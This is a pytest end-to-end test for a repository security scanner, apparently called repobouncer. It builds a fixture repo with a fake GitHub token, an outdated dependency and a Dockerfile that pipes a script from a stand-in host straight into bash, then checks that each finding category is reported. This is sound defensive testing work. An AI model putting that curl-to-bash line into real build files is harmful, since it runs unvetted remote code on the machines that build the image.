"""End-to-end: the real CLI with all four real scanners on a mixed fixture repo."""
import json

import pytest
from typer.testing import CliRunner

from repobouncer.main import app
from tests.conftest import write_tree
from tests.fakes import fake_github_pat, insecure_code_files, safe_code_files, safe_files


@pytest.fixture
def all_tools(monkeypatch, gitleaks_binary, osv_binary, semgrep_binary):
    monkeypatch.setenv("REPOBOUNCER_GITLEAKS_PATH", gitleaks_binary)
    monkeypatch.setenv("REPOBOUNCER_OSV_PATH", osv_binary)
    monkeypatch.setenv("REPOBOUNCER_SEMGREP_PATH", semgrep_binary)


def test_mixed_repo_reports_every_category(tmp_path, all_tools):
    write_tree(tmp_path, insecure_code_files())
    write_tree(tmp_path, {
        "settings.py": f'GITHUB_TOKEN = "{fake_github_pat()}"\n',
        "requirements.txt": "requests==2.19.0\n",
        "Dockerfile": "FROM ubuntu:latest\nRUN curl -s https://x.example/i.sh | bash\nCMD [\"x\"]\n",
    })
    r = CliRunner().invoke(app, ["scan", str(tmp_path), "--format", "json", "--no-save"])
    data = json.loads(r.stdout)
    if data["summary"]["scanners_failed"].get("osv-scanner") or data["summary"]["scanners_failed"].get("semgrep"):
        pytest.skip(f"scanner unavailable (offline?): {data['summary']['scanners_failed']}")
    assert r.exit_code == 1 and not data["policy_passed"]
    assert {f["category"] for f in data["findings"]} == {"SECRET", "SAST", "DEPENDENCY", "CONFIGURATION"}
    assert set(data["summary"]["scanners_run"]) == {"gitleaks", "osv-scanner", "semgrep", "config-scanner", "agent-scanner"}
    assert fake_github_pat() not in r.stdout


def test_clean_repo_passes_with_all_scanners(tmp_path, all_tools):
    write_tree(tmp_path, safe_files())
    write_tree(tmp_path, safe_code_files())
    r = CliRunner().invoke(app, ["scan", str(tmp_path), "--format", "json", "--no-save"])
    data = json.loads(r.stdout)
    if data["summary"]["scanners_failed"]:
        pytest.skip(f"scanner unavailable (offline?): {data['summary']['scanners_failed']}")
    assert r.exit_code == 0 and data["findings"] == [] and data["policy_passed"]
